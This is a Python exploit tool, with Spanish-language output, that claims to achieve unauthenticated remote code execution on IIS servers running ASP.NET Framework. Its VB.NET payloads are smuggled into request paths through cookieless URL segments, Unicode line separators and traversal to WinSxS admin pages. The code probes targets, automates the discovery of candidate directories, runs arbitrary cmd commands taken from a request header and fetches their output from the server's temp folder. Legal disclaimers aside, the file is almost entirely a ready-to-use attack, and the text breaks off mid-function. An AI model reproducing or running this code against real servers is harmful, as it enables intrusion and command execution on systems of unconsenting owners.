#!/usr/bin/env python3
import argparse
import json
import os
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit




LS = "\u2028"          
LQ = "\u201c"          
RQ = "\u201d"         

RCE_PREFIX = "NEMESIIS-RCE:"
END_MARKER = "NEMESIIS-END"
OUT_FILE = "o"
ERR_FILE = "e"

CMD_HEADER = "X-C"
TOKEN_HEADER = "X-NT"


MAX_SEGMENT_DEFAULT = 260


PHYS_PATH_LIMIT = 259

DOTS_DEFAULT = 8

PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"

DISCLAIMER = (
    "Aviso legal (importante)\n"
    "  Esta herramienta solo puede usarse en pruebas de seguridad con\n"
    "  【autorización por escrito】 del propietario del sistema objetivo.\n"

)

def _enable_ansi_on_windows():

    if os.name != "nt":
        return
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except (AttributeError, OSError):
        pass

USE_COLOR = sys.stdout.isatty()
if USE_COLOR:
    _enable_ansi_on_windows()

class _C:
    RESET = "\x1b[0m"
    BOLD = "\x1b[1m"
    RED = "\x1b[91m"
    GREEN = "\x1b[92m"
    YELLOW = "\x1b[93m"
    CYAN = "\x1b[96m"


def colorize(text, *codes):
    if not USE_COLOR:
        return str(text)
    return "".join(codes) + str(text) + _C.RESET


def info(msg=""):
    print(colorize("[*]", _C.CYAN), msg)


def good(msg=""):
    print(colorize("[+]", _C.GREEN, _C.BOLD), msg)


def bad(msg=""):
    print(colorize("[-]", _C.RED, _C.BOLD), msg)


def warn(msg=""):
    print(colorize("[!]", _C.YELLOW, _C.BOLD), msg)

BANNER = (
    "==============================================================\n"
    "  Pap4yo - CVE-2026-142748 Exploit - NemesIIS\n"
    "  Ejecución remota de código no autenticada en IIS + ASP.NET Framework\n"
    "=============================================================="
)

LEGAL_NOTICE = (
    """ Esta herramienta se distribuye únicamente con fines de investigación en seguridad, auditoría y pruebas de penetración. El uso de esta herramienta contra sistemas sin autorización explícita y por escrito del propietario es ilegal en la mayoría de jurisdicciones y constituye un delito penal.
"""
)

def banner():
    print(colorize(BANNER, _C.CYAN, _C.BOLD))
    for line in LEGAL_NOTICE.splitlines():
        warn(line)
    print()


_SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789"
    "-._~!$'()*+,;=:@&"
)


WINSXS_PREFIX = "Windows/WinSxS/"
WINSXS_FILE_DEFAULT = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), "winsxs.txt")
CACHE_FILE_DEFAULT = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), ".nemesiis_cache")

WINSXS_BUILTIN = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",

    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",

    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",

    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",

    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",

    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",


    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9", 
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",  
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",  
]


def parse_winsxs_text(text):
    out, seen = [], set()
    for raw in text.splitlines():
        name = raw.split("#", 1)[0].strip()
        if not name or name in seen:
            continue
        seen.add(name)
        out.append(name)
    return out


def load_winsxs(path=None):
    if path:
        try:
            with open(path, "r", encoding="utf-8") as fh:
                names = parse_winsxs_text(fh.read())
        except OSError:
            names = []
        if names:
            return names

    try:
        with open(WINSXS_FILE_DEFAULT, "r", encoding="utf-8") as fh:
            names = parse_winsxs_text(fh.read())
        if names:
            return names
    except OSError:
        pass

    return list(WINSXS_BUILTIN)



def cache_get(target, cache_file):
    try:
        with open(cache_file) as f:
            data = json.load(f)
        entry = data.get(target)
        if isinstance(entry, dict):
            return entry.get("candidate")
        return entry
    except (OSError, ValueError):
        return None


def cache_set(target, candidate, cache_file):
    try:
        try:
            with open(cache_file) as f:
                data = json.load(f)
            if not isinstance(data, dict):
                data = {}
        except (OSError, ValueError):
            data = {}
        data[target] = {"candidate": candidate, "at": time.time()}
        with open(cache_file, "w") as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
    except OSError:
        pass


def cache_del(target, cache_file):
    try:
        with open(cache_file) as f:
            data = json.load(f)
        if isinstance(data, dict):
            data.pop(target, None)
            with open(cache_file, "w") as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
    except (OSError, ValueError):
        pass


def winsxs_name(target_rel):
    if target_rel.startswith(WINSXS_PREFIX):
        return target_rel[len(WINSXS_PREFIX):].split("/", 1)[0]
    return target_rel



def pct(text):
    out = []
    for ch in text:
        if ch in _SAFE:
            out.append(ch)
        else:
            for byte in ch.encode("utf-8"):
                out.append("%%%02X" % byte)
    return "".join(out)


def check_segment(text):
    for badch in ("/", "?", "\\", "\r", "\n", "\x00"):
        if badch in text:
            raise ValueError("el payload contiene el carácter prohibido %r" % badch)
    if '"' in text:
        raise ValueError("el payload contiene una comilla doble ASCII")



def payload_lines(kind, colon=True, source="header"):
    head = (":" if colon else "") + RQ + ",1)"

    if kind == "check":
        body = [
            "Dim r=HttpContext.Current.Response",
            "r.Write(" + LQ + RCE_PREFIX + RQ
              + " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")"
              + " & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
            "r.End",
        ]
    elif kind == "spawn":
        if source == "header":
            cmd_expr = "HttpContext.Current.Request.Headers(" + LQ + CMD_HEADER + RQ + ")"
        else:
            cmd_expr = "System.Environment.GetEnvironmentVariable(" + LQ + "NC" + RQ + ")"
        body = [
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("
              + LQ + "cmd" + RQ + "," + cmd_expr + ")"
              + "With{.UseShellExecute=False}).WaitForExit()",
        ]
    elif kind == "read":
        body = [
            "Dim r=HttpContext.Current.Response",
            "Dim t=System.IO.Path.GetTempPath",
            "r.WriteFile(t & " + LQ + OUT_FILE + RQ + ")",
            "r.WriteFile(t & " + LQ + ERR_FILE + RQ + ")",
            "r.End",
        ]
    else:
        raise ValueError("tipo de payload desconocido %r" % kind)

    lines = [
        head,
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        *body,
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ]
    return lines


def payload_text(kind, colon=True, **kw):
    return LS.join(payload_lines(kind, colon=colon, **kw))



def _assert_segment(segment, limit):
    limit = limit or MAX_SEGMENT_DEFAULT
    if len(segment) > limit:
        raise SystemExit(
            "[!] El segmento de inyección mide %d > %d. UrlSegmentMaxLength "
            "de http.sys por defecto es 260; una URL más larga devuelve 400 "
            "directamente desde http.sys (antes de IIS/ASP.NET). "
            "Acorta el payload, o sube --max-segment si el objetivo ha "
            "elevado ese valor de registro."
            % (len(segment), limit))


def _make_segment(body, nonce):
    segment = body + LS + "'" + nonce
    check_segment(segment)
    return segment


def _cookieless_path(base_path, segment, suffix, pathinfo_depth):
    return (
        base_path.rstrip("/")
        + "/(X(A))/" + pct(segment)
        + suffix
        + "/" + PATHINFO_PAD
        + "/..?" + "\\.." * pathinfo_depth
        + PATHINFO_QUERY
    )


def build_path_universal(target_rel, base_path, body, nonce,
                         dots=DOTS_DEFAULT, max_segment=MAX_SEGMENT_DEFAULT):
    segment = _make_segment(body, nonce)
    _assert_segment(segment, max_segment)

    components = target_rel.split("/")
    pathinfo_depth = 1 + dots + len(components) + 1

    return _cookieless_path(base_path, segment,
                            "/..." * dots + "/" + target_rel, pathinfo_depth)


def build_path_page_cookieless(page, base_path, body, nonce,
                               max_segment=MAX_SEGMENT_DEFAULT):
    segment = _make_segment(body, nonce)
    _assert_segment(segment, max_segment)

    parts = page.strip("/").split("/")
    pathinfo_depth = 1 + 1 + len(parts) + 1

    return _cookieless_path(base_path, segment,
                            "/..." + "/" + "/".join(parts), pathinfo_depth)


def build_path_page(page, base_path, body, nonce, min_segment=250,
                    max_segment=MAX_SEGMENT_DEFAULT):
    raw = _make_segment(body, nonce)
    segment = "A" * max(0, min_segment - len(raw)) + raw
    _assert_segment(segment, max_segment)

    return (base_path.rstrip("/") + "/" + pct(segment)
            + "/..%20/" + page.lstrip("/"))



def _recv_all(sock, timeout):
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            data = sock.recv(65536)
        except socket.timeout:
            break
        except OSError:
            break
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)


def _dechunk(body):
    out, rest = [], body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return b"".join(out)
        out.append(rest[:size])
        rest = rest[size + 2:]
    return b"".join(out)


class NetError(Exception):
    pass


_TLS_CONTEXT = {}


def _tls_context(verify):
    ctx = _TLS_CONTEXT.get(bool(verify))
    if ctx is None:
        ctx = ssl.create_default_context()
        if not verify:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        _TLS_CONTEXT[bool(verify)] = ctx
    return ctx


def _proxy_connect(conn, host, port):
    try:
        conn.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                      % (host, port, host, port)).encode("ascii"))
        resp = bytearray()
        while b"\r\n\r\n" not in resp:
            chunk = conn.recv(4096)
            if not chunk:
                break
            resp += chunk
    except OSError as exc:
        conn.close()
        raise NetError("CONNECT contra el proxy falló: %s" % exc)


def _connect(host, port, timeout):
    try:
        return socket.create_connection((host, port), timeout=timeout)
    except socket.gaierror as exc:
        raise NetError("No se pudo resolver el host %s: %s" % (host, exc))
    except socket.timeout:
        raise NetError("Timeout conectando a %s:%d (%.0fs) — revisa red, "
                       "firewall, puerto" % (host, port, timeout))
    except ConnectionRefusedError:
        raise NetError("Conexión a %s:%d rechazada — puerto cerrado o "
                       "bloqueado por firewall" % (host, port))
    except OSError as exc:
        raise NetError("Conexión a %s:%d fallida: %s" % (host, port, exc))


def http_request(target, path, headers=None, timeout=15.0,
                 verify_tls=False, proxy=None):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target debe ser una URL http(s)://host[:port]")

    tls = parts.scheme == "https"
    host = parts.hostname
    port = parts.port or (443 if tls else 80)

    lines = [
        "GET " + path + " HTTP/1.1",
        "Host: " + parts.netloc,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    ]
    for name, value in (headers or {}).items():
        lines.append("%s: %s" % (name, value))
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")

    if proxy:
        phost, _, pport = proxy.partition(":")
        conn = _connect(phost, int(pport or 8080), timeout)
        if tls:
            _proxy_connect(conn, host, port)
    else:
        conn = _connect(host, port, timeout)

    try:
        if tls:
            ctx = _tls_context(verify_tls)
            try:
                conn = ctx.wrap_socket(conn, server_hostname=host)
            except ssl.SSLCertVerificationError as exc:
                raise NetError(
                    "Falló la validación del certificado TLS: %s\n"
                    "    Es la validación que activa --verify-tls; "
                    "quita ese parámetro para omitirla." % exc)
            except ssl.SSLError as exc:
                raise NetError(
                    "Falló el handshake TLS: %s\n"
                    "    Puede que el objetivo solo soporte TLS 1.0/1.1 y "
                    "tu OpenSSL los tenga desactivados." % exc)
            except OSError as exc:
                raise NetError(
                    "Conexión interrumpida durante el handshake TLS: %s\n"
                    "    Puede que el proxy/intermediario acepte el CONNECT "
                    "pero no reenvíe realmente." % exc)
        conn.settimeout(timeout)

        try:
            conn.sendall(request)
        except OSError as exc:
            raise NetError("Fallo al enviar la petición: %s" % exc)

        return _recv_all(conn, timeout)
    finally:
        try:
            conn.close()
        except OSError:
            pass


def split_response(raw):
    head, _, body = raw.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        body = _dechunk(body)
    return head.decode("latin-1"), body



def candidate_dirs(args):
    explicit = list(getattr(args, "winsxs", None) or [])
    if explicit:
        return explicit
    return load_winsxs(getattr(args, "winsxs_file", None))


def send_attempt(args, target_rel, nonce, headers, body, technique):
    limit = getattr(args, "max_segment", MAX_SEGMENT_DEFAULT)
    if technique == "page":
        path = build_path_page(args.page, args.base_path, body, nonce,
                               max_segment=limit)
    elif technique == "page-cookieless":
        path = build_path_page_cookieless(args.page, args.base_path, body, nonce,
                                          max_segment=limit)
    else:
        path = build_path_universal(target_rel, args.base_path, body, nonce,
                                    dots=getattr(args, "dots", DOTS_DEFAULT),
                                    max_segment=limit)

    if args.dry_run:
        print("GET " + path)
        return None

    raw = http_request(args.target, path, headers=headers, timeout=args.timeout,
                       verify_tls=getattr(args, "verify_tls", False),
                       proxy=args.proxy)
    head, payload = split_response(raw)
    status = head.split("\r\n", 1)[0] if head else "(sin respuesta)"

    if args.verbose:
        print("--- cabecera de respuesta ---")
        print(head)
        print("--- cuerpo (%d bytes) ---" % len(payload))
        print(payload[:800].decode("latin-1", "replace"))

    return status, payload, path


def diagnose(status, body_text=""):
    body = body_text or ""

    if "IpRestrictionModule" in body:
        return ("El objetivo tiene restricción por IP: IpRestrictionModule "
                "devuelve 0x80070005 (E_ACCESSDENIED) en BeginRequest. Tu "
                "IP de origen no está en la lista blanca — esto no es un "
                "problema de la vulnerabilidad, la petición no llega a "
                "ASP.NET. Hay que lanzarla desde un rango permitido, o que "
                "el propietario lo permita temporalmente.")
    if "RequestFilteringModule" in body:
        return ("RequestFilteringModule rechazó la petición: extensión/ruta "
                "bloqueada por requestFiltering. Revisa fileExtensions, "
                "hiddenSegments, denyUrlSequences.")
    if "UrlAuthorizationModule" in body:
        return "UrlAuthorizationModule rechazó la ruta (reglas de authorization de web.config)."
    if "CustomErrorModule" in body or "httpErrors" in body:
        return "httpErrors/customErrors ha reescrito la respuesta a una página de error; no se ve el estado original."

    if "302" in status:
        return ("302: redirección. Un salto a login implica que la ruta "
                "exige autenticación (la compilación de page ocurre tras "
                "AuthorizeRequest, la autenticación bloquea antes de "
                "compilar); un salto a errorFE.aspx u otra página de error "
                "implica que el fichero no existe — causa habitual: la "
                "aplicación tiene targetFramework >= 4.6.2, el "
                "procesamiento heredado de rutas está desactivado y '...' "
                "ya no se trata como '..'.")
    if "400" in status:
        return ("400 Bad Request: petición rechazada por http.sys/ASP.NET. "
                "Puede ser targetFramework >= 4.6.2 (procesamiento "
                "heredado desactivado), maxUrlLength reducido, o que el "
                "sitio no sea ASP.NET Framework.")
    if "404" in status:
        return ("404: la travesía no ha llegado a una página real. "
                "Probablemente no coincide el nombre del directorio WinSxS; "
                "usa --winsxs con el nombre correcto (en la máquina "
                "objetivo: dir C:\\Windows\\WinSxS\\*aspnet_webadmin*). "
                "Si usas --technique page, comprueba además que la ruta "
                "física supere %d caracteres, o la comprobación débil de "
                "ruta no se activa." % PHYS_PATH_LIMIT)
    if "500" in status:
        return ("500: la página se parseó pero falló compilación/ejecución. "
                "Puede que el payload no compile, o que el objetivo ya "
                "tenga el parche del 2026-12-08 (ya corregido).")
    if "403" in status:
        return "403: rechazo a nivel de IIS, revisa requestFiltering / reglas WAF."
    return "Sin impacto. Usa --verbose para ver la respuesta en crudo."


def resolve_targets(args):
    if args.technique in ("page", "page-cookieless"):
        return [""]
    if args.page_path:
        return [args.page_path]
    out = []
    for entry in candidate_dirs(args):
        entry = entry.replace("\\", "/")
        if entry.startswith(WINSXS_PREFIX) or "/" in entry:
            out.append(entry)
        else:
            out.append(WINSXS_PREFIX + entry + "/default.aspx")
    return out


def needs_colon(technique):
    return technique != "page"


def _send(args, target_rel, nonce, headers, body, technique, tries=2):
    last = None
    for _ in range(tries):
        try:
            return send_attempt(args, target_rel, nonce, headers, body, technique)
        except NetError as exc:
            last = exc
    raise last



def discover_candidate(args, targets=None, headers=None):
    if targets is None:
        targets = resolve_targets(args)
    body = payload_text("check", colon=needs_colon(args.technique))
    token = uuid.uuid4().hex
    probe_headers = dict(headers or {})
    probe_headers[TOKEN_HEADER] = token

    total = len(targets)
    info("Descubriendo candidato WinSxS (%d a probar)..." % total)

    net_fails = 0
    winner = None
    winner_status = ""
    winner_body = ""

    for idx, target_rel in enumerate(targets, 1):
        short = winsxs_name(target_rel) if target_rel else "(default)"
        progress = "[%d/%d] %s" % (idx, total, short)

        try:
            result = _send(args, target_rel, uuid.uuid4().hex[:8],
                           probe_headers, body, args.technique)
            net_fails = 0
        except NetError as exc:
            net_fails += 1
            info("%s -> error de red: %s"
                 % (progress, str(exc).splitlines()[0]))
            if net_fails >= 3:
                bad("3 fallos de red consecutivos; abortando descubrimiento")
                break
            continue

        if result is None:
            continue

        status, payload, _ = result
        text = payload.decode("latin-1", "replace")

        marker = RCE_PREFIX + token + ":"
        if marker in text:
            name = text.split(marker, 1)[1]
            name = re.split(r"[\s<>&\"']", name, 1)[0]
            good("%s -> %s  VULNERABLE (máquina=%s)"
                 % (progress, status, name))
            return target_rel, status, text, True

        if " 200 " in status or " 500 " in status:
            if not winner:
                winner = target_rel
                winner_status = status
                winner_body = text
                warn("%s -> %s  (directorio existe, sin marcador; "
                     "se probará igualmente)" % (progress, status))
            continue

        if args.verbose:
            info("%s -> %s" % (progress, status))

    if winner:
        return winner, winner_status, winner_body, False
    return None, None, "", False



def cmd_check(args):
    nonce = args.nonce or uuid.uuid4().hex[:8]
    token = uuid.uuid4().hex
    body = payload_text("check", colon=needs_colon(args.technique))

    info("target   : %s" % args.target)
    info("técnica  : %s" % args.technique)
    info("token    : %s" % token)

    targets = resolve_targets(args)

    counts = {}
    last_body = ""
    net_fails = 0
    winner = None
    winner_status = ""
    confirmed = False

    for target_rel in targets:
        label = target_rel or args.page or "(página en webroot)"
        try:
            result = _send(args, target_rel, nonce,
                           {TOKEN_HEADER: token}, body, args.technique)
            net_fails = 0
        except NetError as exc:
            net_fails += 1
            warn("%s error de red (omitido): %s"
                 % (label, str(exc).splitlines()[0]))
            if net_fails >= 3:
                bad("3 candidatos seguidos fallan en la capa de red; el "
                    "objetivo puede estar inestable o inalcanzable")
                break
            continue

        if result is None:
            continue

        status, payload, _ = result
        text = payload.decode("latin-1", "replace")
        last_body = text
        info("%s -> %s" % (label, status))
        counts[status] = counts.get(status, 0) + 1

        marker = RCE_PREFIX + token + ":"
        if marker in text:
            name = text.split(marker, 1)[1]
            name = re.split(r"[\s<>&\"']", name, 1)[0]
            good("VULNERABLE  nombre de máquina=%s"
                 % colorize(name, _C.GREEN, _C.BOLD))
            winner = target_rel
            winner_status = status
            confirmed = True
            break

        if not winner and (" 200 " in status or " 500 " in status):
            winner = target_rel
            winner_status = status

        if args.stop_on_first:
            break

    if args.dry_run:
        return 0

    if winner:
        win_name = winsxs_name(winner)
        print()
        if confirmed:
            good("Candidato WinSxS CONFIRMADO: %s"
                 % colorize(win_name, _C.GREEN, _C.BOLD))
        else:
            warn("Candidato WinSxS POTENCIAL: %s"
                 % colorize(win_name, _C.YELLOW, _C.BOLD))
            warn("  (respondió %s sin marcador; puede requerir ajustar "
                 "el payload)" % winner_status)
        good("Reutilízalo para evitar re-descubrimiento:")
        good("  --winsxs %s" % win_name)
        if not args.no_cache:
            cache_set(args.target, win_name, args.cache_file)
        return 0

    warn("Vulnerabilidad no confirmada.")
    if counts:
        top = max(counts, key=counts.get)
        warn("%d candidatos, estado más común %s (%d veces)."
             % (sum(counts.values()), top, counts[top]))
        warn(diagnose(top, last_body))
    return 1


def decode_console(data):
    for enc in ("utf-8", "cp936", "cp437", "cp1252"):
        try:
            return data.decode(enc)
        except UnicodeDecodeError:
            continue
    return data.decode("latin-1", "replace")


def _build_cmdline(command):
    redirect = (" > %TEMP%\\" + OUT_FILE
                + " 2> %TEMP%\\" + ERR_FILE)

    return ("/c (" + command + ")" + redirect
            + " & echo " + END_MARKER + ">>%TEMP%\\" + OUT_FILE)


def _run_once(args, targets, spawn_body, read_body, command):
    cmdline = _build_cmdline(command)

    viable = 0
    tried = 0
    net_fails = 0
    last_status = ""
    last_body = ""

    for target_rel in targets:
        tried += 1
        try:
            status1, payload1, _ = _send(args, target_rel,
                                         uuid.uuid4().hex[:8],
                                         {CMD_HEADER: cmdline}, spawn_body,
                                         args.technique)
            net_fails = 0
        except NetError as exc:
            net_fails += 1
            last_status = str(exc).splitlines()[0]
            if net_fails >= 3:
                bad("3 candidatos seguidos fallan en la capa de red; el "
                    "objetivo puede estar inestable o inalcanzable")
                break
            continue
        last_status = status1
        last_body = decode_console(payload1)

        if " 200 " not in status1 and " 500 " not in status1:
            if args.stop_on_first:
                break
            continue

        viable += 1
        for attempt in range(args.read_retries):
            try:
                status2, payload2, _ = _send(args, target_rel,
                                             uuid.uuid4().hex[:8], {},
                                             read_body, args.technique)
            except NetError as exc:
                last_status = str(exc).splitlines()[0]
                break
            text = decode_console(payload2)
            if END_MARKER in text:
                stdout, _, rest = text.partition(END_MARKER)
                return (True, stdout.rstrip("\r\n"), rest.strip("\r\n"),
                        status1, tried, viable, last_body, target_rel)
            if " 200 " not in status2:
                break
            time.sleep(args.read_delay)

        if args.stop_on_first:
            break

    return False, "", "", last_status, tried, viable, last_body, None


def _report_failure(args, status, tried, viable, body=""):
    if viable == 0:
        bad("%d candidatos no llegaron a entrar en compilación (último "
            "estado: %s)" % (tried, status or "(sin respuesta)"))
        bad(diagnose(status, body))
        if args.base_path in ("", "/"):
            bad("Si el objetivo es una sub-aplicación (p. ej. /owa/auth de "
                "OWA, la ruta de sitio de SharePoint, etc.), indica el "
                "punto de entrada con --base-path.")
    else:
        bad("El comando se ejecutó pero no se recuperó la salida "
            "(spawn=%s)" % status)
        bad("Puede que %TEMP% no sea escribible, que el app pool se esté "
            "reiniciando, o que un EDR bloquee esa línea de comando.")


def cmd_exec(args):
    colon = needs_colon(args.technique)
    spawn_body = payload_text("spawn", colon=colon)
    read_body = payload_text("read", colon=colon)

    info("target : %s" % args.target)
    info("comando: %s" % args.cmd)

    primary, fallback = [], []
    auto = False

    if args.winsxs or args.page_path or \
            args.technique in ("page", "page-cookieless"):
        primary = resolve_targets(args)
    else:
        cached = None
        if not args.no_cache:
            cached = cache_get(args.target, args.cache_file)

        all_targets = resolve_targets(args)

        if cached and not args.refresh_cache:
            candidate_rel = WINSXS_PREFIX + cached + "/default.aspx"
            info("Usando candidato en caché: %s" % cached)
            info("  (usa --refresh-cache para re-descubrir)")
            primary = [candidate_rel]
            fallback = [t for t in all_targets if t != candidate_rel]
            auto = True
        elif args.dry_run:
            info("dry-run: descubrimiento omitido; mostrando el primer "
                 "candidato de la lista")
            primary = all_targets[:1]
            auto = True
        else:
            info("Descubriendo candidato WinSxS automáticamente...")
            winner, wstatus, _, confirmed = discover_candidate(args, all_targets)
            if winner is None:
                bad("Ningún candidato WinSxS respondió como página válida.")
                bad("Sugerencias:")
                bad("  · usa --technique page con una página VB existente")
                bad("  · en la máquina objetivo: "
                    "dir C:\\Windows\\WinSxS\\*aspnet_webadmin*")
                bad("  · luego pasa el nombre exacto con --winsxs")
                return 1
            win_name = winsxs_name(winner)
            info("Candidato elegido: %s (estado %s%s)"
                 % (win_name, wstatus,
                    "" if confirmed else ", sin marcador"))
            if not args.no_cache:
                cache_set(args.target, win_name, args.cache_file)
            primary = [winner]
            fallback = [t for t in all_targets if t != winner]
            auto = True

    if args.dry_run:
        cmdline = _build_cmdline(args.cmd)
        for t in primary:
            info("=== candidato: %s ==="
                 % (winsxs_name(t) if t else "(default)"))
            info("--- petición 1: spawn ---")
            send_attempt(args, t, args.nonce or "deadbeef",
                         {CMD_HEADER: cmdline}, spawn_body, args.technique)
            info("--- petición 2: read ---")
            send_attempt(args, t, args.nonce or "deadbeef",
                         {}, read_body, args.technique)
        return 0

    ok, out, err, status, tried, viable, body, _ = _run_once(
        args, primary, spawn_body, read_body, args.cmd)

    if not ok and auto and fallback and not args.no_fallback:
        warn("El candidato principal falló; probando el resto de la lista...")
        ok2, out2, err2, status2, tried2, viable2, body2, target2 = _run_once(
            args, fallback, spawn_body, read_body, args.cmd)
        if ok2:
            if not args.no_cache and target2:
                cache_set(args.target, winsxs_name(target2), args.cache_file)
            ok, out, err, status = ok2, out2, err2, status2
        else:
            status = status2 or status
            body = body2 or body

    if ok:
        if out:
